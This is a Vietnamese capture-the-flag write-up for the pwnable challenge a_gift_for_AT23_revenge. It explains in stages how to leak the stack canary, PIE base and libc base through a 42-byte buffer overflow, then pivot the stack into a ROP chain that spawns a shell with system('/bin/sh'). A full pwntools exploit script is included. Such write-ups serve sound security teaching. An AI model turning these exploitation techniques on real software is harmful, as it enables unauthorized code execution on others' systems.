# a_gift_for_AT23_revenge---Write-up-----KCSC Recruitment 2027
Hướng dẫn cách giải bài a_gift_for_AT23_revenge cho anh em mới chơi pwnable.

**Author:** Nguyễn Cao Nhân aka Nhân Sigma

**Category:** Binary Exploitation

**Date:** 21/12/2026

## 1. Mục tiêu

Bài này y chang bài **a_gift_for_AT23** mỗi tội chỉ cho **BOF** 42 byte. Không sao vẫn quá dư để làm, giờ thì hãy xem ta sẽ leak **Libc** và ghi ROPchain sao.

## 2. Cách thực thi

Đầu tiên là kiểm tra stack frame của nó

<img width="900" height="230" alt="image" src="https://github.com/user-attachments/assets/c49f63cd-7586-4a5e-8ead-d4f62668bd5f" />

Lúc này thì ta không thể nào ghi đè tới **Libc** được nữa rồi, nên ta tạm thời khoan leak nó, ta sẽ leak **Stack** và **Canary** trước để làm việc khác.

```Python
payload = b'A' * 25
p.sendafter(b'> ', payload)

p.recvuntil(b'A' * 25)
canary = u64(b'\x00' + p.recv(7))
log.success(f'Canary : {hex(canary)}')

rbp = u64(p.recv(6) + b'\x00\x00')
log.success(f'RBP : {hex(rbp)}')
```

Sau đó vẫn như cũ là quay lại `main()` để có thêm 2 lần nữa, tiện thể thì lần quay về này ta leak luôn **PIE** để làm 1 việc siêu quan trọng.

```Python
payload = b'\x00' * 0x18
payload += p64(canary)
payload += p64(rbp)
payload += b'\xab'

p.sendafter(b'> ', payload)

p.sendafter(b'> ', b'A' * 40)

p.recvuntil(b'A' * 40)
pie = u64(p.recv(6) + b'\x00\x00') - 0x12b0
log.success(f'PIE : {hex(pie)}')
```

Ok giờ có đủ rồi bắt đầu thôi. Đầu tiên là để leak được **Libc** thì ta cần ghi đè tới nó để khi in ra sẽ in ra nó luôn, nhưng mà làm sao để ghi đè tới nó được ?

<img width="662" height="145" alt="image" src="https://github.com/user-attachments/assets/f3d3d381-da61-4517-a423-629d7b1e6c42" />

<img width="672" height="75" alt="image" src="https://github.com/user-attachments/assets/aa750362-2ff9-49a0-844c-0a6e35c86671" />

Ta sẽ thay RBP thành 1 chỗ có **Libc** nằm trong khoảng `rbp - 0x20`và RIP thành `0x55555555522d` để ghi vào đó. Lúc này ta sẽ cần tìm 1 chỗ phù hợp

<img width="900" height="251" alt="image" src="https://github.com/user-attachments/assets/ce6bed18-9981-455a-8e53-5610d8720934" />

Vừa có **Libc** trong `buf`, mà RIP lại là **PIE**, đẹp thế còn gì.

```Python
payload = b'\x00' * 0x18
payload += p64(canary)
payload += p64(rbp + 0xc0)
payload += b'\x2d'

p.sendafter(b'> ', payload)

p.send(b'A' * 24)

p.recvuntil(b'A' * 24)
leak_libc = u64(p.recv(6) + b'\x00\x00')
log.success(f'Leak Libc : {hex(leak_libc)}')
libc.address = leak_libc - 0x2a758
log.success(f'Libc Base : {hex(libc.address)}')
```

Ok sau khi có **Libc** thì ta sẽ tạo 1 chuỗi ROPchain và ghi vào `buf` sau đó **Stack Pivot** về đây là xong.

```Python
payload = p64(libc.address + 0x3d61d)
payload += p64(next(libc.search(b'/bin/sh')))
payload += p64(libc.symbols['system'])
payload += p64(canary)
payload += p64(rbp + 0x98)
payload += p64(pie + 0x12a0)

p.sendafter(b'> ', payload)
```

<img width="1000" height="205" alt="image" src="https://github.com/user-attachments/assets/1c6656a0-8afb-4917-bd0b-6558a255f0d5" />

Vậy là xong thêm 1 bài, bài này khá là bình thường 🐧. Nói chứ bài này medium đột lốt easy-medium, đúng là flex trình.

## 3. Exploit

```Python
from pwn import *

libc = ELF('./libc.so.6')

p = process('./a_gift_for_AT23_revenge_patched')
# p = remote('62.171.183.36', 30012)

payload = b'A' * 25
p.sendafter(b'> ', payload)

p.recvuntil(b'A' * 25)
canary = u64(b'\x00' + p.recv(7))
log.success(f'Canary : {hex(canary)}')

rbp = u64(p.recv(6) + b'\x00\x00')
log.success(f'RBP : {hex(rbp)}')

payload = b'\x00' * 0x18
payload += p64(canary)
payload += p64(rbp)
payload += b'\xab'

p.sendafter(b'> ', payload)

p.sendafter(b'> ', b'A' * 40)

p.recvuntil(b'A' * 40)
pie = u64(p.recv(6) + b'\x00\x00') - 0x12b0
log.success(f'PIE : {hex(pie)}')

payload = b'\x00' * 0x18
payload += p64(canary)
payload += p64(rbp + 0xc0)
payload += b'\x2d'

p.sendafter(b'> ', payload)

p.send(b'A' * 24)

p.recvuntil(b'A' * 24)
leak_libc = u64(p.recv(6) + b'\x00\x00')
log.success(f'Leak Libc : {hex(leak_libc)}')
libc.address = leak_libc - 0x2a758
log.success(f'Libc Base : {hex(libc.address)}')

payload = p64(libc.address + 0x3d61d)
payload += p64(next(libc.search(b'/bin/sh')))
payload += p64(libc.symbols['system'])
payload += p64(canary)
payload += p64(rbp + 0x98)
payload += p64(pie + 0x12a0)

p.sendafter(b'> ', payload)

p.interactive()
```
